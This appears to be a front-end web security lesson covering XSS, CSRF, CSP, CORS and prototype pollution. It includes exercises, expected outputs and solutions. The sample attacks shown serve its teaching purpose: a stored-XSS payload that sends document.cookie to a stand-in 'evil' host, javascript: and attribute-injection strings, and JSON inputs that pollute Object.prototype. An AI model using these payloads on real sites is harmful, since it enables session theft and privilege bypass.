---
title: "Web security for front-end engineers: XSS, CSRF, CSP, CORS, prototype pollution"
description: The attacks senior front-end interviews ask about, how each works in the browser, and the defenses that actually stop them.
minutes: 16
objectives:
  - Distinguish stored, reflected and DOM-based XSS and apply context-aware output encoding
  - Explain CSRF and why SameSite cookies plus tokens defeat it
  - Write a Content-Security-Policy with nonces and explain what it blocks
  - Describe CORS from the browser's side, including preflights and credentials
  - Exploit and fix prototype pollution in a deep-merge utility
---

## Explain it like I'm 10

Websites can be attacked through the browser. In XSS an attacker sneaks their own script into your page. In CSRF another site tricks the browser into sending a request with your logged-in cookies. Defences include escaping what you display, cookie settings, a page policy listing allowed script sources, and understanding the browser's rules for cross-site requests. A sneaky JavaScript-only bug, prototype pollution, lets attackers change behaviour shared by all objects.

Think of a class noticeboard. XSS is someone pinning a note that says "everyone give me your lunch money" and the board reading it out as if the teacher wrote it. CSRF is a stranger handing you a signed permission slip you did not mean to sign.

Example: a comment saying "<script>steal()</script>" must be shown as plain text, not run.

**Words to know**
- **XSS (cross-site scripting)**: attacker script running inside your site.
- **CSRF (cross-site request forgery)**: another site making the browser send authenticated requests.
- **SameSite cookie**: a setting that stops cookies being sent on cross-site requests.
- **CSP (Content-Security-Policy)**: a header listing which scripts and sources may run.
- **CORS**: browser rules for when a page may read responses from another origin.
- **Prototype pollution**: injecting properties into Object.prototype so every object inherits them.

## XSS: running the attacker's script in your origin

Cross-site scripting means attacker-controlled data is interpreted as **code** in your page. Once it runs, it has your origin: it reads non-HttpOnly cookies, `localStorage`, calls your APIs with the user's session, and rewrites the page.

| Kind | Where the payload lives | Example |
|---|---|---|
| **Stored** | Saved on the server (comment, profile name) and served to every viewer | `<img src=x onerror=fetch('//evil/?c='+document.cookie)>` as a username |
| **Reflected** | In the request (query string), echoed back by the server in the response | `/search?q=<script>...</script>` rendered as "Results for ..." |
| **DOM-based** | Never touches the server; client JS moves a *source* into a *sink* | `el.innerHTML = location.hash.slice(1)` |

DOM XSS sources: `location.*`, `document.referrer`, `postMessage` data, `window.name`, storage. Sinks: `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `new Function`, `setTimeout(string)`, `javascript:` URLs in `href`/`src`, and React's `dangerouslySetInnerHTML`.

### Output encoding is context-dependent

There is no single "escape" function. The same string needs different encoding depending on where it lands:

| Context | Encoding | Note |
|---|---|---|
| HTML text node | `& < > " '` to entities | or just use `textContent` |
| HTML attribute (quoted) | entity-encode, always quote the attribute | unquoted attributes break on spaces |
| URL in `href`/`src` | validate scheme (`https:` / `mailto:`) then `encodeURIComponent` for parts | `javascript:alert(1)` contains no `<` |
| Inside `<script>` / JS string | JSON-encode and escape `</` | better: put data in a `data-` attribute |
| CSS | avoid; allow-list values | |

```js run
const escapeHtml = s => s.replace(/[&<>"']/g, c => (
  { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));

const payload = `<img src=x onerror="alert(1)">`;
console.log(escapeHtml(payload));

// URL context: escaping HTML does nothing against this
const href = "javascript:alert(document.cookie)";
const safeUrl = u => { try { return ["https:", "http:", "mailto:"].includes(new URL(u, "https://app.example").protocol) ? u : "#"; } catch { return "#"; } };
console.log(safeUrl(href), safeUrl("https://ok.example/a"), safeUrl("/relative"));
```

Frameworks help: React, Vue and Angular escape interpolated text by default, so XSS in those apps usually comes from the escape hatches (`dangerouslySetInnerHTML`, `v-html`, `bypassSecurityTrust*`), `href={userUrl}`, or server-side templates. When you must render user HTML, sanitize with **DOMPurify** and consider **Trusted Types** (`require-trusted-types-for 'script'`), which makes the browser reject plain strings at `innerHTML`-style sinks.

## CSRF: making the browser send the user's cookies for you

The browser attaches cookies to requests to a site no matter which page initiated them. An attacker page can auto-submit `<form action="https://bank.example/transfer" method=POST>` and the bank sees a valid session.

Defenses, in order of value:

1. **`SameSite` cookies.** `Lax` (the default in modern browsers) withholds cookies on cross-site subresource requests and cross-site POSTs, but still sends them on top-level GET navigations. `Strict` withholds them on all cross-site requests. `None` requires `Secure` and restores the old behavior (needed for genuine third-party embeds).
2. **Anti-CSRF token**: a per-session random value the server embeds in the page and requires back in a header or form field. The attacker's page cannot read it (same-origin policy).
3. **Require a custom header** (`X-Requested-With`) or JSON content type: cross-origin pages cannot send these without a CORS preflight the server will refuse.
4. Check `Origin` / `Sec-Fetch-Site` headers server-side.

Never change state on GET: `Lax` deliberately lets top-level GETs through.

> XSS beats every CSRF defense: script running in your origin can read the token and send same-origin requests. Fix XSS first.

## Content-Security-Policy: limiting what injected markup can do

CSP is a response header that tells the browser which sources of script, style, frames, and connections are allowed. A strict, modern policy:

```text
Content-Security-Policy:
  script-src 'nonce-r4nd0m' 'strict-dynamic';
  object-src 'none';
  base-uri 'none';
  frame-ancestors 'self';
  report-to csp-endpoint
```

* Inline scripts run only if they carry `nonce="r4nd0m"` (a fresh random value per response). Injected `<script>` and `onerror=` handlers have no nonce, so they are blocked.
* `'strict-dynamic'` lets a trusted (nonced) script load further scripts, so you do not need to allow-list CDNs.
* Avoid `'unsafe-inline'` and `'unsafe-eval'`; they switch most of the protection off.
* `frame-ancestors` replaces `X-Frame-Options` for clickjacking.
* Roll out with `Content-Security-Policy-Report-Only` first and watch reports.

CSP is defense in depth: it reduces the impact of an XSS bug, it does not fix it.

## CORS from the browser's side

The **same-origin policy** stops a page from *reading* responses from another origin (scheme + host + port). CORS is the server's way to opt in to being read.

* **Simple requests** (GET/HEAD/POST with form-like content types and no custom headers) are sent immediately; the browser then hides the response unless it has `Access-Control-Allow-Origin` matching the page's origin.
* Anything else (PUT/DELETE, `Content-Type: application/json`, `Authorization` header) triggers a **preflight** `OPTIONS` request with `Access-Control-Request-Method/Headers`. The real request is sent only if the preflight answer allows it. `Access-Control-Max-Age` caches the answer.
* **Credentials**: `fetch(url, { credentials: "include" })` sends cookies only if the response has `Access-Control-Allow-Credentials: true` and a specific origin. `*` is not allowed with credentials.

Key point for interviews: CORS is **not** a server-side protection. A simple POST still reaches the server and has side effects; CORS only decides whether JS may read the response. Tools like curl ignore it entirely. "Fixing" a CORS error by reflecting any `Origin` with credentials enabled lets every site read your users' data.

## Prototype pollution

If code copies attacker-controlled keys into objects, the key `__proto__` (or `constructor.prototype`) reaches `Object.prototype`, and every object in the program inherits the attacker's property. Typical source: `JSON.parse` of a request body or query string fed into a deep `merge`, `set(obj, "a.b.c", v)`, or `qs`-style parsers. Typical impact: bypassing `if (user.isAdmin)` checks, or feeding gadgets in templating libraries that lead to code execution.

```js run
function unsafeMerge(target, source) {
  for (const key in source) {
    if (typeof source[key] === "object" && source[key] !== null) {
      if (typeof target[key] !== "object" || target[key] === null) target[key] = {};
      unsafeMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

// JSON.parse creates an OWN property literally named "__proto__"
const body = JSON.parse('{"theme":"dark","__proto__":{"isAdmin":true}}');
unsafeMerge({}, body);

const victim = {};
console.log(`victim.isAdmin = ${victim.isAdmin}`);
delete Object.getPrototypeOf(victim).isAdmin; // clean up the global damage (this is Object.prototype)
console.log(`after cleanup = ${({}).isAdmin}`);
```

`target["__proto__"]` reads the getter on `Object.prototype` and returns `Object.prototype` itself, so the recursion writes into it.

Fixes, layered:

* Skip dangerous keys: `__proto__`, `constructor`, `prototype`.
* Copy only own properties (`Object.keys` / `Object.hasOwn`), never `for...in` over inherited ones.
* Create maps with `Object.create(null)` or use a `Map` for dictionaries keyed by user input.
* Validate input with a schema that rejects unknown keys.
* As a global hardening step, `Object.freeze(Object.prototype)` at startup (test your dependencies first). Node has `--disable-proto=delete`.

```js exercise id=safe-merge
// Make safeMerge immune to prototype pollution while still deep-merging normal keys.
function safeMerge(target, source) {
  for (const key in source) {
    // TODO: skip dangerous keys and inherited properties
    if (typeof source[key] === "object" && source[key] !== null) {
      if (typeof target[key] !== "object" || target[key] === null) target[key] = {};
      safeMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

const attacks = [
  '{"__proto__":{"polluted":"yes"}}',
  '{"constructor":{"prototype":{"polluted":"yes"}}}',
  '{"a":{"__proto__":{"polluted":"yes"}}}',
];
for (const a of attacks) safeMerge({}, JSON.parse(a));
console.log(`polluted: ${({}).polluted === undefined ? "no" : "YES"}`);
delete Object.prototype.polluted;

const merged = safeMerge({ ui: { theme: "light", size: 12 } }, JSON.parse('{"ui":{"theme":"dark"},"lang":"en"}'));
console.log(JSON.stringify(merged));
```

```text expect id=safe-merge
polluted: no
{"ui":{"theme":"dark","size":12},"lang":"en"}
```

```js solution id=safe-merge
const BLOCKED = new Set(["__proto__", "constructor", "prototype"]);
function safeMerge(target, source) {
  for (const key of Object.keys(source)) {
    if (BLOCKED.has(key)) continue;
    const value = source[key];
    if (typeof value === "object" && value !== null) {
      if (!Object.hasOwn(target, key) || typeof target[key] !== "object" || target[key] === null) target[key] = {};
      safeMerge(target[key], value);
    } else {
      target[key] = value;
    }
  }
  return target;
}

const attacks = [
  '{"__proto__":{"polluted":"yes"}}',
  '{"constructor":{"prototype":{"polluted":"yes"}}}',
  '{"a":{"__proto__":{"polluted":"yes"}}}',
];
for (const a of attacks) safeMerge({}, JSON.parse(a));
console.log(`polluted: ${({}).polluted === undefined ? "no" : "YES"}`);
delete Object.prototype.polluted;

const merged = safeMerge({ ui: { theme: "light", size: 12 } }, JSON.parse('{"ui":{"theme":"dark"},"lang":"en"}'));
console.log(JSON.stringify(merged));
```

```js exercise id=escape-contexts
// Implement renderLink(text, url) returning an <a> tag string that is safe:
// - text is HTML-escaped
// - url is allowed only for http:, https: and mailto: (relative URLs resolve against https://app.example); otherwise use "#"
// - the href attribute value is HTML-escaped and quoted
function renderLink(text, url) {
  // TODO
  return `<a href="${url}">${text}</a>`;
}
console.log(renderLink("Docs", "https://docs.example/?a=1&b=2"));
console.log(renderLink("<b>hi</b>", "javascript:alert(1)"));
console.log(renderLink('Say "x"', '/p" onmouseover="alert(1)'));
```

```text expect id=escape-contexts
<a href="https://docs.example/?a=1&amp;b=2">Docs</a>
<a href="#">&lt;b&gt;hi&lt;/b&gt;</a>
<a href="/p&quot; onmouseover=&quot;alert(1)">Say &quot;x&quot;</a>
```

```js solution id=escape-contexts
const esc = s => String(s).replace(/[&<>"']/g, c => (
  { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));
function renderLink(text, url) {
  let href = "#";
  try {
    const { protocol } = new URL(url, "https://app.example");
    if (["http:", "https:", "mailto:"].includes(protocol)) href = url;
  } catch {}
  return `<a href="${esc(href)}">${esc(text)}</a>`;
}
console.log(renderLink("Docs", "https://docs.example/?a=1&b=2"));
console.log(renderLink("<b>hi</b>", "javascript:alert(1)"));
console.log(renderLink('Say "x"', '/p" onmouseover="alert(1)'));
```

## eval and friends

`eval`, `new Function`, `setTimeout("string")` and `import()` of user-supplied URLs turn data into code. Besides XSS risk, `eval` blocks engine optimizations for the enclosing function and is blocked by any CSP without `'unsafe-eval'`. Parse data with `JSON.parse`; dispatch on names with an object or `Map` lookup.

## Interview check

**Q: What is the difference between stored, reflected and DOM XSS, and which does a server-side WAF not see?**
> Stored is persisted and served to all viewers; reflected is echoed from the request; DOM XSS happens entirely in client JS moving a source (`location.hash`, `postMessage`) into a sink (`innerHTML`). Fragment-based DOM XSS never reaches the server, so server filters cannot see it.

**Q: React escapes output. How do React apps still get XSS?**
> `dangerouslySetInnerHTML` with unsanitized HTML, `href`/`src` bound to user URLs (`javascript:` scheme), server-rendered state injected into `<script>` without escaping `</script>`, and third-party scripts. Sanitize with DOMPurify, validate URL schemes, serialize state safely, and add CSP/Trusted Types.

**Q: Does SameSite=Lax fully solve CSRF?**
> Mostly for POSTs, but it still sends cookies on top-level cross-site GET navigations, so state-changing GETs remain vulnerable, and same-site subdomains are not cross-site. Combine it with CSRF tokens or custom-header checks and `Origin` validation.

**Q: A teammate says "CORS protects our API from other sites." Correct them.**
> CORS relaxes the same-origin policy for reads; it is enforced by browsers only. Simple cross-origin requests still reach the server and cause side effects; non-browser clients ignore CORS. Auth, CSRF defenses and server-side authorization are what protect the API.

**Q: How does prototype pollution happen and how do you prevent it?**
> A recursive merge or path setter copies a user key `__proto__` (or `constructor.prototype`), so the write lands on `Object.prototype` and every object inherits it. Block those keys, copy only own properties, use `Object.create(null)` or `Map` for user-keyed data, validate with schemas, and optionally freeze `Object.prototype`.
